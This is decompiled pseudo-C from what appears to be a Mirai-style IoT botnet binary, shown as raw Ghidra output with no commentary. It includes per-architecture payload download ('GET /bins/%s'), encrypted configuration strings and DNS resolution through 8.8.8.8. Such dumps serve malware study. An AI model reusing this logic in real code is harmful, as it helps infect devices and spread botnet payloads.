      puVar77 = local_19ac;
      goto LAB_0004bf50;
    }
    uVar79 = iVar27 + uVar79;
LAB_0004d498:
  } while (uVar79 < 0x1c);
  puVar68[2] = 0x78;
  uVar79 = 0xb;
  local_19a4 = local_19ac;
LAB_00050920:
  *puVar69 = uVar79;
  puVar77 = local_19a4;
  goto LAB_0004bf50;
code_r0x0004c870:
  local_19a4 = (uint *)(uVar86 + 5);
  puVar81 = local_19a4;
  if (uVar86 == 0xfffffffa) goto LAB_00050fc8;
LAB_0004c87c:
  if (2 < uVar79) {
    uVar79 = uVar79 - 3;
    uVar86 = 0;
    do {
      iVar27 = iVar26 + uVar86;
      cVar61 = *(char *)(iVar27 + 0x1c);
      bVar95 = cVar61 == 'v';
      if (bVar95) {
        cVar61 = *(char *)(iVar27 + 0x1d);
      }
      if ((bVar95 && cVar61 == '4') && (*(char *)(iVar27 + 0x1e) == 'l')) {
        if (uVar86 != 0xfffffffc) {
          *puVar50 = 4;
        }
        break;
      }
      uVar86 = uVar86 + 1;
    } while (uVar86 <= uVar79);
    uVar86 = 0;
    do {
      iVar27 = iVar26 + uVar86;
      cVar61 = *(char *)(iVar27 + 0x1c);
      bVar95 = cVar61 == 'v';
      if (bVar95) {
        cVar61 = *(char *)(iVar27 + 0x1d);
      }
      if ((bVar95 && cVar61 == '5') && (*(char *)(iVar27 + 0x1e) == 'l')) {
        if (uVar86 != 0xfffffffc) {
          *puVar50 = 5;
        }
        break;
      }
      uVar86 = uVar86 + 1;
    } while (uVar86 <= uVar79);
    uVar86 = 0;
    do {
      iVar27 = iVar26 + uVar86;
      cVar61 = *(char *)(iVar27 + 0x1c);
      bVar95 = cVar61 == 'v';
      if (bVar95) {
        cVar61 = *(char *)(iVar27 + 0x1d);
      }
      if ((bVar95 && cVar61 == '6') && (*(char *)(iVar27 + 0x1e) == 'l')) {
        if (uVar86 != 0xfffffffc) {
          *puVar50 = 5;
        }
        break;
      }
      uVar86 = uVar86 + 1;
    } while (uVar86 <= uVar79);
    uVar86 = 0;
    do {
      iVar27 = iVar26 + uVar86;
      cVar61 = *(char *)(iVar27 + 0x1c);
      bVar95 = cVar61 == 'v';
      if (bVar95) {
        cVar61 = *(char *)(iVar27 + 0x1d);
      }
      if ((bVar95 && cVar61 == '7') && (*(char *)(iVar27 + 0x1e) == 'l')) {
        if (uVar86 != 0xfffffffc) {
          *puVar50 = 7;
        }
        break;
      }
      uVar86 = uVar86 + 1;
    } while (uVar86 <= uVar79);
  }
  puVar77 = local_19a4;
  if (0 < (int)local_19a4) {
    iVar27 = FUN_00051110(puVar43);
    puVar23 = DAT_0008723c;
    if (iVar27 == 0) {
      if (-1 < (int)*puVar43) {
        FUN_00063784();
      }
      uVar79 = *puVar48;
joined_r0x0005011c:
      if (uVar79 != 0) {
        thunk_FUN_0005b784();
        *puVar48 = 0;
        *puVar47 = 0;
        *puVar46 = 0;
      }
      if (*puVar49 != 0) {
        thunk_FUN_0005b784();
        *puVar49 = 0;
        *(byte *)puVar45 = 0;
      }
      *puVar43 = 0xffffffff;
LAB_00050598:
      *puVar69 = 0;
    }
    else {
      if (*(char *)((int)DAT_0008723c + 0x17e) != '\0') {
        FUN_00039b20(local_1278);
        pbVar91 = (byte *)puVar23[0x5e];
        uVar79 = (uint)*(ushort *)(puVar23 + 0x5f);
        FUN_00036ff0(&local_278,local_1278,0x100);
        if (uVar79 != 0) {
          iVar27 = 0;
          uVar88 = 0;
          iVar28 = 0;
          uVar86 = 1;
          do {
            uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
            iVar27 = (iVar27 + 1) % 0x100;
            bVar42 = *(byte *)((int)&local_278 + iVar27);
            uVar88 = bVar42 + uVar88;
            sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
            iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
            bVar62 = *(byte *)((int)&local_278 + iVar29);
            *(undefined1 *)((int)&local_278 + iVar27) =
                 *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
            iVar28 = (uint)bVar62 + iVar28;
            *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
            if (-1 < (int)uVar86) {
              uVar64 = uVar86 >> 0x1f | uVar86 << 1;
            }
            uVar79 = uVar79 - 1;
            uVar75 = *(byte *)((int)&local_278 +
                              ((uint)*(byte *)((int)&local_278 + (iVar28 + uVar88 & 0xff)) +
                               (uint)*(byte *)((int)&local_278 + iVar29) & 0xff)) ^ uVar64;
            uVar86 = uVar75 & 0xff;
            *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^ ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
            pbVar91 = pbVar91 + 1;
            uVar86 = uVar64;
          } while (uVar79 != 0);
        }
        *(undefined1 *)((int)puVar23 + 0x17e) = 0;
      }
      uVar73 = puVar23[0x5e];
      uVar79 = *puVar43;
      uVar58 = FUN_000621e4(uVar73);
      FUN_0005dc50(uVar79,uVar73,uVar58);
      FUN_0005dc50(*puVar43,"\r\n",2);
      puVar23 = DAT_0008723c;
      if (*(char *)((int)DAT_0008723c + 0x17e) == '\0') {
        FUN_00039b20(local_1278);
        pbVar91 = (byte *)puVar23[0x5e];
        uVar79 = (uint)*(ushort *)(puVar23 + 0x5f);
        FUN_00036ff0(&local_278,local_1278,0x100);
        if (uVar79 != 0) {
          iVar27 = 0;
          bVar42 = 0;
          cVar61 = '\0';
          uVar86 = 1;
          do {
            iVar27 = (iVar27 + 1) % 0x100;
            cVar3 = *(char *)((int)&local_278 + iVar27);
            bVar42 = cVar3 + bVar42;
            sVar1 = (short)iVar27 + (ushort)bVar42;
            iVar28 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
            cVar2 = *(char *)((int)&local_278 + iVar28);
            *(undefined1 *)((int)&local_278 + iVar27) =
                 *(undefined1 *)((int)&local_278 + (uint)bVar42);
            cVar61 = cVar2 + cVar61;
            *(char *)((int)&local_278 + (uint)bVar42) = cVar3;
            uVar88 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
            if (-1 < (int)uVar86) {
              uVar88 = uVar86 >> 0x1f | uVar86 << 1;
            }
            uVar79 = uVar79 - 1;
            uVar64 = *(byte *)((int)&local_278 +
                              ((uint)*(byte *)((int)&local_278 + (uint)(byte)(cVar61 + bVar42)) +
                               (uint)*(byte *)((int)&local_278 + iVar28) & 0xff)) ^ uVar88;
            uVar86 = uVar64 & 0xff;
            *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^ ((byte)(uVar64 << 3) | (byte)(uVar86 >> 5));
            pbVar91 = pbVar91 + 1;
            uVar86 = uVar88;
          } while (uVar79 != 0);
        }
        *(undefined1 *)((int)puVar23 + 0x17e) = 1;
      }
      uVar79 = 10;
LAB_0004f708:
      *puVar69 = uVar79;
    }
    goto LAB_0004bf64;
  }
LAB_0004bf50:
  local_19a4 = puVar77;
  puVar81 = local_19a4;
  if (local_19a4 == (uint *)0x0) goto LAB_00050fc8;
LAB_0004bf64:
  puVar81 = (uint *)*puVar56;
  if ((int)puVar81 <= (int)local_19a4) {
    local_19a4 = puVar81;
  }
  uVar79 = (int)puVar81 - (int)local_19a4;
  *puVar56 = uVar79;
  FUN_000617c4(puVar55,(char *)((int)puVar55 + (int)local_19a4),uVar79);
  goto LAB_0004bf8c;
LAB_0004e300:
  if (-1 < (int)*puVar43) {
    FUN_00063784();
  }
  if (*puVar48 != 0) {
    thunk_FUN_0005b784();
    *puVar48 = 0;
    *puVar47 = 0;
    *puVar46 = 0;
  }
  if (*puVar49 != 0) {
    thunk_FUN_0005b784();
    *puVar49 = 0;
    *(byte *)puVar45 = 0;
  }
  local_19a4 = (uint *)0xffffffff;
  *puVar43 = 0xffffffff;
  *puVar69 = 0;
  goto LAB_0004bf64;
LAB_00050dcc:
  iVar27 = 0;
  do {
    if (*(int *)(*puVar81 + iVar27 * 4) != 0) {
      thunk_FUN_0005b784();
      uVar79 = puVar81[1];
      *(undefined4 *)(*puVar81 + iVar27 * 4) = 0;
    }
    iVar27 = iVar27 + 1;
  } while (iVar27 < (int)uVar79);
  if (*puVar81 != 0) {
    thunk_FUN_0005b784();
  }
  thunk_FUN_0005b784(puVar81);
  uVar79 = *puVar43;
  bVar62 = (byte)*puVar45 + 1;
  bVar42 = *(byte *)(*puVar49 + 0x198);
  *(byte *)puVar45 = bVar62;
  if (bVar62 == bVar42) {
    if (-1 < (int)uVar79) {
      FUN_00063784();
    }
    if (*puVar48 != 0) {
      thunk_FUN_0005b784();
      *puVar48 = 0;
      *puVar47 = 0;
      *puVar46 = 0;
    }
    if (*puVar49 != 0) {
      thunk_FUN_0005b784();
      *puVar49 = 0;
      *(byte *)puVar45 = 0;
    }
    *puVar43 = 0xffffffff;
    *puVar69 = 0;
  }
  else {
    if (-1 < (int)uVar79) {
      FUN_00063784();
      *puVar43 = 0xfffffffe;
    }
    if (*puVar48 != 0) {
      thunk_FUN_0005b784();
      *puVar48 = 0;
      *puVar47 = 0;
      *puVar46 = 0;
    }
    *puVar43 = 0xffffffff;
    *puVar69 = 0;
    uStack_126f = 0;
    cStack_1270 = '\0';
    local_126c = 0;
    if (*puVar43 != 0xffffffff) {
      FUN_00063784();
    }
    puVar77 = (uint *)FUN_0005ddb4(2,1,0);
    *puVar43 = (uint)puVar77;
    puVar81 = puVar48;
    if (puVar77 != (uint *)0xffffffff) {
      FUN_00061b28(puVar56,0,0x404);
      *puVar48 = uVar24;
      puVar68[0x10a] = uVar65;
      puVar68[0x10d] = uVar71;
      puVar68[0x10e] = uVar92;
      puVar68[0x10d] = 0;
      uVar79 = FUN_0005b224(puVar77,3,0);
      FUN_0005b224(puVar77,4,uVar79 | 0x800);
      *puVar69 = 1;
      uVar79 = *puVar43;
      local_1278._2_2_ = (undefined2)*puVar53;
      *puVar54 = DAT_000872a8;
      uStack_1274 = *puVar52;
      local_1278[0] = '\x02';
      local_1278[1] = '\0';
      FUN_0005da54(uVar79,local_1278);
      puVar81 = puVar77;
    }
  }
LAB_00050fc8:
  uVar86 = *puVar69;
LAB_00050fd8:
  local_19a4 = puVar81;
  if (uVar86 == 0) goto LAB_0004bb4c;
  goto LAB_0004bd80;
}


// ---------------------------------------------------------
// Function: FUN_00051110 @ 00051110
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined4 FUN_00051110(int param_1)

{
  char *pcVar1;
  char cVar2;
  char cVar3;
  short sVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  undefined4 uVar9;
  char *pcVar10;
  uint uVar11;
  byte bVar12;
  char *pcVar13;
  int iVar14;
  int iVar15;
  char cVar16;
  char *pcVar17;
  uint uVar18;
  byte *pbVar19;
  undefined2 local_24c;
  undefined2 local_24a;
  undefined4 local_248;
  undefined4 local_244;
  undefined4 local_240;
  undefined4 local_23c;
  undefined8 local_238 [32];
  undefined1 auStack_138 [276];
  
  iVar8 = DAT_00086e38;
  sVar4 = *(short *)(param_1 + 0x41c);
  pcVar17 = "x86";
  switch(sVar4) {
  case 3:
    break;
  case 8:
    pcVar17 = "mpsl";
    if (*(char *)(param_1 + 0x41e) == '\x02') {
      pcVar17 = "mips";
    }
    break;
  case 0x14:
    pcVar17 = "ppc";
    break;
  case 0x28:
    uVar18 = *(int *)(param_1 + 0x420) - 4;
    if (uVar18 < 4) {
      pcVar17 = (&PTR_s_arm4o_0002618c)[uVar18];
    }
    else {
      pcVar17 = "arm5o";
    }
    break;
  default:
    if (sVar4 == 0x3e) {
      pcVar17 = "x64";
      break;
    }
    if (sVar4 == 0xb7) {
      pcVar17 = "arm64";
      break;
    }
  case 4:
  case 5:
  case 6:
  case 7:
  case 9:
  case 10:
  case 0xb:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0xf:
  case 0x10:
  case 0x11:
  case 0x12:
  case 0x13:
  case 0x15:
  case 0x16:
  case 0x17:
  case 0x18:
  case 0x19:
  case 0x1a:
  case 0x1b:
  case 0x1c:
  case 0x1d:
  case 0x1e:
  case 0x1f:
  case 0x20:
  case 0x21:
  case 0x22:
  case 0x23:
  case 0x24:
  case 0x25:
  case 0x26:
  case 0x27:
    pcVar17 = "arm5e";
  }
  if ((DAT_00086e38 == 0) || (iVar5 = FUN_00061fa4(&DAT_00086e20,pcVar17), iVar5 != 0)) {
    iVar8 = DAT_00086e58;
    if ((DAT_00086e58 == 0) || (iVar5 = FUN_00061fa4(&DAT_00086e40,pcVar17), iVar5 != 0)) {
      iVar8 = DAT_00086e78;
      if ((DAT_00086e78 == 0) || (iVar5 = FUN_00061fa4(&DAT_00086e60,pcVar17), iVar5 != 0)) {
        iVar8 = DAT_0008723c;
        if (*(char *)(DAT_0008723c + 0x1e) != '\0') {
          FUN_00039b20(auStack_138);
          uVar18 = (uint)*(ushort *)(iVar8 + 0x1c);
          pbVar19 = *(byte **)(iVar8 + 0x18);
          FUN_00036ff0(local_238,auStack_138,0x100);
          if (uVar18 != 0) {
            iVar5 = 0;
            bVar12 = 0;
            cVar16 = '\0';
            uVar6 = 1;
            do {
              iVar5 = (iVar5 + 1) % 0x100;
              cVar2 = *(char *)((int)local_238 + iVar5);
              bVar12 = cVar2 + bVar12;
              sVar4 = (short)iVar5 + (ushort)bVar12;
              iVar14 = (int)(short)(sVar4 - (sVar4 + ((ushort)(sVar4 >> 0xf) >> 7 & 0xff) & 0xff00))
              ;
              cVar3 = *(char *)((int)local_238 + iVar14);
              *(undefined1 *)((int)local_238 + iVar5) =
                   *(undefined1 *)((int)local_238 + (uint)bVar12);
              cVar16 = cVar3 + cVar16;
              *(char *)((int)local_238 + (uint)bVar12) = cVar2;
              uVar7 = (uVar6 >> 0x1f | uVar6 << 1) ^ 0xd800a4;
              if (-1 < (int)uVar6) {
                uVar7 = uVar6 >> 0x1f | uVar6 << 1;
              }
              uVar6 = uVar7;
              uVar18 = uVar18 - 1;
              uVar7 = *(byte *)((int)local_238 +
                               ((uint)*(byte *)((int)local_238 + (uint)(byte)(cVar16 + bVar12)) +
                                (uint)*(byte *)((int)local_238 + iVar14) & 0xff)) ^ uVar6;
              uVar11 = uVar7 & 0xff;
              *pbVar19 = *pbVar19 ^ (byte)(uVar11 >> 4) ^ ((byte)(uVar7 << 3) | (byte)(uVar11 >> 5))
              ;
              pbVar19 = pbVar19 + 1;
            } while (uVar18 != 0);
          }
          *(undefined1 *)(iVar8 + 0x1e) = 0;
        }
        pbVar19 = *(byte **)(iVar8 + 0x18);
        if (pbVar19 == (byte *)0x0) {
          FUN_00039b20(auStack_138);
          *(undefined1 *)(iVar8 + 0x1e) = 1;
          return 0;
        }
        iVar5 = FUN_0005db18(pbVar19,&local_23c);
        FUN_00039b20(auStack_138);
        uVar18 = (uint)*(ushort *)(iVar8 + 0x1c);
        FUN_00036ff0(local_238,auStack_138,0x100);
        if (uVar18 != 0) {
          iVar14 = 0;
          bVar12 = 0;
          cVar16 = '\0';
          uVar6 = 1;
          do {
            iVar14 = (iVar14 + 1) % 0x100;
            cVar2 = *(char *)((int)local_238 + iVar14);
            bVar12 = cVar2 + bVar12;
            sVar4 = (short)iVar14 + (ushort)bVar12;
            iVar15 = (int)(short)(sVar4 - (sVar4 + ((ushort)(sVar4 >> 0xf) >> 7 & 0xff) & 0xff00));
            cVar3 = *(char *)((int)local_238 + iVar15);
            *(undefined1 *)((int)local_238 + iVar14) =
                 *(undefined1 *)((int)local_238 + (uint)bVar12);
            cVar16 = cVar3 + cVar16;
            *(char *)((int)local_238 + (uint)bVar12) = cVar2;
            uVar7 = (uVar6 >> 0x1f | uVar6 << 1) ^ 0xd800a4;
            if (-1 < (int)uVar6) {
              uVar7 = uVar6 >> 0x1f | uVar6 << 1;
            }
            uVar6 = uVar7;
            uVar18 = uVar18 - 1;
            uVar7 = *(byte *)((int)local_238 +
                             ((uint)*(byte *)((int)local_238 + (uint)(byte)(cVar16 + bVar12)) +
                              (uint)*(byte *)((int)local_238 + iVar15) & 0xff)) ^ uVar6;
            uVar11 = uVar7 & 0xff;
            *pbVar19 = *pbVar19 ^ (byte)(uVar11 >> 4) ^ ((byte)(uVar7 << 3) | (byte)(uVar11 >> 5));
            pbVar19 = pbVar19 + 1;
          } while (uVar18 != 0);
        }
        *(undefined1 *)(iVar8 + 0x1e) = 1;
        if ((iVar5 == 1) && (iVar8 = FUN_0005ddb4(2,1,0), -1 < iVar8)) {
          local_238[0] = ram0x00015638;
          local_238[1] = DAT_00015640;
          FUN_0005dcb4(iVar8,1,0x42,local_238,0x10);
          FUN_0005dcb4(iVar8,1,0x43,local_238,0x10);
          local_24c = 2;
          local_24a = FUN_0005db10(0x50);
          local_248 = local_23c;
          local_240 = 0;
          local_244 = 0;
          iVar5 = FUN_0005da54(iVar8,&local_24c);
          if (iVar5 == 0) {
            uVar9 = FUN_0005ea00(auStack_138,0xa0,"GET /bins/%s HTTP/1.0\r\nHost: x\r\n\r\n",pcVar17
                                );
            FUN_0005dc50(iVar8,auStack_138,uVar9);
            pcVar10 = (char *)thunk_FUN_0005c234(0x80000);
            if (pcVar10 != (char *)0x0) {
              uVar18 = 0;
              do {
                uVar7 = uVar18;
                uVar6 = FUN_0005dbf0(iVar8,pcVar10 + uVar7,0x80000 - uVar7,0);
                if ((int)uVar6 < 1) {
                  FUN_00063784(iVar8);
                  if (((int)uVar7 < 1) || (uVar18 = uVar7, uVar7 < 4)) goto LAB_00051810;
                  goto LAB_000516dc;
                }
                uVar18 = uVar6 + uVar7;
              } while ((int)uVar18 < 0x80000);
              FUN_00063784(iVar8);
LAB_000516dc:
              iVar8 = 0;
              do {
                if ((pcVar10[iVar8] == '\r') && (pcVar13 = pcVar10 + iVar8, pcVar13[1] == '\n')) {
                  pcVar1 = pcVar13 + 2;
                  if (*pcVar1 == '\r') {
                    pcVar13 = (char *)(uint)(byte)pcVar13[3];
                  }
                  if (*pcVar1 == '\r' && pcVar13 == (char *)0xa) {
                    uVar18 = (uVar18 - iVar8) - 4;
                    pcVar13 = pcVar10 + iVar8 + 4;
                    goto LAB_00051744;
                  }
                }
                iVar8 = iVar8 + 1;
                pcVar13 = pcVar10;
                if (uVar7 + (uVar6 & ~((int)uVar6 >> 0x1f)) + -3 == iVar8) {
LAB_00051744:
                  if ((0xffff < (int)uVar18) && (iVar8 = thunk_FUN_0005c234(uVar18), iVar8 != 0)) {
                    FUN_00036ff0(iVar8,pcVar13,uVar18);
                    thunk_FUN_0005b784(pcVar10);
                    iVar15 = DAT_00087260;
                    iVar5 = DAT_00087260 * 0x20;
                    iVar14 = DAT_00087260 * 8;
                    DAT_00087260 = (DAT_00087260 + 1) % 3;
                    if ((&DAT_00086e38)[iVar14] != 0) {
                      thunk_FUN_0005b784();
                    }
                    (&DAT_00086e38)[iVar14] = iVar8;
                    *(undefined4 *)(&DAT_00086e34 + iVar5) = 0;
                    (&DAT_00086e3c)[iVar15 * 8] = uVar18;
                    FUN_00062304(&DAT_00086e20 + iVar5,pcVar17,0x17);
                    DAT_000872f7 = 0;
                    DAT_0008725c = iVar8;
                    FUN_00062304(&DAT_000872e0,pcVar17,0x17);
                    *(int *)(param_1 + 0x430) = iVar8;
                    *(uint *)(param_1 + 0x434) = uVar18;
                    return 1;
                  }
LAB_00051810:
                  thunk_FUN_0005b784(pcVar10);
                  return 0;
                }
              } while( true );
            }
          }
          FUN_00063784(iVar8);
        }
        return 0;
      }
      iVar5 = 2;
    }
    else {
      iVar5 = 1;
    }
  }
  else {
    iVar5 = 0;
  }
  uVar9 = (&DAT_00086e3c)[iVar5 * 8];
  DAT_0008725c = iVar8;
  FUN_00062304(&DAT_000872e0,pcVar17,0x17);
  *(int *)(param_1 + 0x430) = iVar8;
  *(undefined4 *)(param_1 + 0x434) = uVar9;
  return 1;
}


// ---------------------------------------------------------
// Function: FUN_00051824 @ 00051824
// ---------------------------------------------------------

undefined4 FUN_00051824(int param_1,int *param_2,undefined4 param_3)

{
  byte bVar1;
  ushort uVar2;
  undefined2 uVar3;
  undefined2 uVar4;
  undefined2 uVar5;
  uint uVar6;
  int iVar7;
  undefined4 uVar8;
  byte *pbVar9;
  uint uVar10;
  int iVar11;
  uint uVar12;
  byte *pbVar13;
  uint uVar14;
  int iVar15;
  uint uVar16;
  uint uVar17;
  byte *pbVar18;
  uint uVar19;
  byte *pbVar20;
  int iVar21;
  byte *pbVar22;
  bool bVar23;
  int local_844;
  undefined4 local_840;
  undefined2 local_83c;
  undefined2 local_83a;
  undefined4 local_838;
  undefined4 local_834;
  undefined4 local_830;
  undefined2 local_82a;
  int local_828;
  undefined2 local_824;
  undefined2 local_822;
  byte abStack_820 [1016];
  undefined2 local_428;
  undefined2 local_426;
  undefined2 local_424;
  undefined2 local_422;
  undefined2 local_420;
  undefined2 local_41e;
  byte local_41c [1012];
  undefined4 local_28;
  
  if (param_1 == 0 || param_2 == (int *)0x0) {
    return 0xffffffff;
  }
  *param_2 = 0;
  param_2[1] = 0;
  FUN_00061b28(local_41c,0,0x3f4);
  uVar16 = DAT_000872c0 ^ DAT_000872d0;
  uVar17 = DAT_000872c4 ^ DAT_000872d4;
  uVar12 = DAT_000872c8 ^ DAT_000872b8;
  DAT_000872c8 = uVar12 ^ DAT_000872c0 << 0x11;
  DAT_000872d4 = uVar16 << 0xd | uVar17 >> 0x13;
  uVar6 = DAT_000872c4 << 0x11;
  DAT_000872c4 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
  DAT_000872cc = DAT_000872cc ^ DAT_000872bc ^ (uVar6 | DAT_000872c0 >> 0xf);
  uVar6 = DAT_000872d0 + DAT_000872b8;
  DAT_000872b8 = uVar16 ^ DAT_000872b8;
  DAT_000872bc = uVar17 ^ DAT_000872bc;
  DAT_000872c0 = uVar12 ^ DAT_000872c0;
  DAT_000872d0 = uVar17 << 0xd | uVar16 >> 0x13;
  uVar3 = FUN_0005db10(uVar6 & 0xffff);
  uVar4 = FUN_0005db10(0x100);
  iVar21 = 1;
  uVar5 = FUN_0005db10(1);
  local_420 = FUN_0005db10(0);
  local_422 = 0;
  local_428 = uVar3;
  local_426 = uVar4;
  local_424 = uVar5;
  local_41e = local_420;
  iVar7 = FUN_0006166c(param_1,0xff);
  uVar6 = iVar7 - param_1;
  if (iVar7 == 0) {
    uVar6 = 0xff;
  }
  if (uVar6 == 0) {
LAB_00051a50:
    local_41c[0] = 0;
  }
  else {
    if (*(char *)(param_1 + uVar6 + -1) == '.') {
      uVar6 = uVar6 - 1;
    }
    if (0xfd < uVar6) {
LAB_00051994:
      local_82a = 0xffff;
      goto LAB_00051a84;
    }
    if (uVar6 == 0) goto LAB_00051a50;
    iVar7 = 0;
    uVar12 = 0;
    do {
      uVar16 = uVar12;
      uVar17 = uVar12;
      if ((int)uVar12 < (int)uVar6) {
        do {
          uVar16 = uVar17;
          if (*(char *)(param_1 + uVar17) == '.') break;
          uVar17 = uVar17 + 1;
          uVar16 = uVar6;
        } while (uVar6 != uVar17);
      }
      if ((uVar16 - uVar12) - 0x40 < 0xffffffc1) goto LAB_00051994;
      *(byte *)((int)&local_828 + iVar7) = (byte)(uVar16 - uVar12);
      uVar12 = uVar16 + 1;
      iVar7 = iVar7 + 1;
    } while (uVar16 != uVar6);
    FUN_00036ff0(local_41c + 1,param_1,uVar6);
    uVar12 = 0;
    pbVar9 = (byte *)&local_828;
    do {
      bVar1 = *pbVar9;
      local_41c[uVar12] = bVar1;
      iVar21 = uVar12 + bVar1;
      uVar12 = iVar21 + 1;
      pbVar9 = pbVar9 + 1;
    } while (uVar12 < uVar6);
    local_41c[uVar12] = 0;
    if (0x3ef < uVar12) goto LAB_00051994;
    iVar21 = iVar21 + 2;
  }
  uVar3 = FUN_0005db10(param_3);
  *(undefined2 *)(local_41c + iVar21) = uVar3;
  *(undefined2 *)(local_41c + iVar21 + 2) = uVar5;
  local_82a = (undefined2)(iVar21 + 0x10U);
  if ((iVar21 + 0x10U & 0xffff) == 0) {
    return 0xffffffff;
  }
LAB_00051a84:
  iVar7 = FUN_0005ddb4(2,1,0);
  if (iVar7 < 0) {
    return 0xffffffff;
  }
  local_83c = 2;
  local_83a = FUN_0005db10(0x35);
  local_838 = FUN_0005db08(0x8080808);
  local_830 = 0;
  local_834 = 0;
  FUN_0005da54(iVar7,&local_83c);
  uVar6 = FUN_0005b224(iVar7,3,0);
  FUN_0005b224(iVar7,4,uVar6 | 0x800);
  local_840 = 4;
  local_844 = iVar7;
  do {
    iVar21 = FUN_0005e40c(&local_844,1,5000);
    if (iVar21 < 1) {
      FUN_00063784(iVar7);
      return 0xffffffff;
    }
    uVar2 = local_840._2_2_;
    if ((local_840 & 0x40000) != 0) {
      local_828 = 0;
      local_28 = 4;
      iVar21 = FUN_0005dabc(iVar7,&local_828,&local_28);
      if (iVar21 < 0) {
        return 0xffffffff;
      }
      if (local_828 != 0) {
        return 0xffffffff;
      }
      uVar3 = FUN_0005db10(local_82a);
      local_828 = CONCAT22(local_828._2_2_,uVar3);
      iVar21 = FUN_0005dc50(iVar7,&local_828,2);
      if ((iVar21 < 0) ||
         (iVar21 = FUN_0005dc50(iVar7,&local_428,local_82a),
         iVar21 == -1 || iVar21 + 1 < 0 != SCARRY4(iVar21,1))) {
        FUN_00063784(iVar7);
        return 0xffffffff;
      }
      local_840 = CONCAT22(local_840._2_2_,1);
      uVar2 = local_840._2_2_;
    }
  } while ((uVar2 & 1) == 0);
  uVar6 = FUN_0005dbf0(iVar7,&local_82a,2,0x4000);
  if (1 < uVar6) {
    uVar8 = FUN_0005dbe8(local_82a);
    local_82a = (undefined2)uVar8;
    pbVar9 = (byte *)FUN_0005dbf0(iVar7,&local_828,uVar8,0x4000);
    FUN_00063784(iVar7);
    if ((byte *)0xb < pbVar9) {
      uVar6 = FUN_0005dbe8(local_822);
      if (uVar6 == 0) {
        return 0;
      }
      uVar12 = FUN_0005dbe8(local_824);
      if (uVar12 == 0) {
        pbVar18 = (byte *)0xc;
      }
      else {
        pbVar13 = (byte *)((int)&local_828 + (int)pbVar9);
        uVar16 = 0;
        pbVar18 = (byte *)0xc;
        bVar23 = true;
        do {
          if ((int)pbVar9 <= (int)pbVar18) {
LAB_00051d2c:
            if (*param_2 != 0) {
              thunk_FUN_0005b784();
            }
            *param_2 = 0;
            param_2[1] = 0;
joined_r0x00051d50:
            if (bVar23) {
              return 0xffffffff;
            }
            break;
          }
          pbVar22 = (byte *)((int)&local_828 + (int)pbVar18);
          pbVar20 = pbVar22;
          while (uVar17 = (uint)*pbVar20, uVar17 != 0) {
            if (0xbf < uVar17) {
              iVar7 = 2;
              if (pbVar20 + 1 < pbVar13) goto LAB_00051ce0;
              goto LAB_00051d2c;
            }
            if (((int)pbVar13 - (int)pbVar20 <= (int)uVar17) ||
               (pbVar20 = pbVar20 + uVar17 + 1, pbVar13 <= pbVar20)) goto LAB_00051d2c;
          }
          iVar7 = 1;
LAB_00051ce0:
          pbVar20 = pbVar20 + (iVar7 - (int)pbVar22);
          if ((int)pbVar20 < 1) goto LAB_00051d2c;
          pbVar20 = pbVar20 + (int)pbVar18;
          pbVar18 = pbVar20 + 4;
          if (pbVar9 < pbVar18) {
            if (*param_2 != 0) {
              thunk_FUN_0005b784();
            }
            *param_2 = 0;
            param_2[1] = 0;
            pbVar18 = pbVar20;
            goto joined_r0x00051d50;
          }
          uVar16 = uVar16 + 1;
          bVar23 = uVar16 < uVar12;
        } while (uVar16 != uVar12);
      }
      pbVar13 = (byte *)((int)&local_828 + (int)pbVar9);
      uVar12 = 0;
      if (uVar6 < 2) {
        uVar6 = 1;
      }
      do {
        if ((int)pbVar9 <= (int)pbVar18) {
LAB_00051fa0:
          if (*param_2 != 0) {
            thunk_FUN_0005b784();
          }
          *param_2 = 0;
          param_2[1] = 0;
          return 0xffffffff;
        }
        pbVar22 = (byte *)((int)&local_828 + (int)pbVar18);
        pbVar20 = pbVar22;
        while (uVar16 = (uint)*pbVar20, uVar16 != 0) {
          if (0xbf < uVar16) {
            iVar7 = 2;
            if (pbVar20 + 1 < pbVar13) goto LAB_00051ddc;
            goto LAB_00051fa0;
          }
          if (((int)pbVar13 - (int)pbVar20 <= (int)uVar16) ||
             (pbVar20 = pbVar20 + uVar16 + 1, pbVar13 <= pbVar20)) goto LAB_00051fa0;
        }
        iVar7 = 1;
LAB_00051ddc:
        if ((int)(pbVar20 + (iVar7 - (int)pbVar22)) < 1) goto LAB_00051fa0;
        pbVar18 = pbVar20 + (iVar7 - (int)pbVar22) + (int)pbVar18;
        pbVar20 = pbVar18 + 10;
        if (pbVar9 < pbVar20) goto LAB_00051fa0;
        uVar3 = *(undefined2 *)(abStack_820 + (int)pbVar18);
        iVar7 = FUN_0005dbe8(*(undefined2 *)((int)&local_828 + (int)pbVar18));
        uVar16 = FUN_0005dbe8(uVar3);
        pbVar18 = pbVar20 + uVar16;
        if (pbVar9 < pbVar18) {
LAB_00051fd8:
          if (*param_2 != 0) {
            thunk_FUN_0005b784();
          }
          goto LAB_00051ff4;
        }
        if (iVar7 == 1 && uVar16 == 4) {
          iVar7 = FUN_0005d0b8(*param_2,param_2[1] * 4 + 4);
          if (iVar7 == 0) goto LAB_00052044;
          uVar8 = *(undefined4 *)((int)&local_828 + (int)pbVar20);
          iVar21 = param_2[1];
          *param_2 = iVar7;
          *(undefined4 *)(iVar7 + iVar21 * 4) = uVar8;
          param_2[1] = iVar21 + 1;
        }
        else if (iVar7 == 0x10) {
          iVar7 = thunk_FUN_0005c234(uVar16 + 1);
          if (iVar7 != 0) {
            if (uVar16 == 0) {
              uVar17 = 0;
            }
            else {
              uVar10 = 0;
              uVar19 = uVar16;
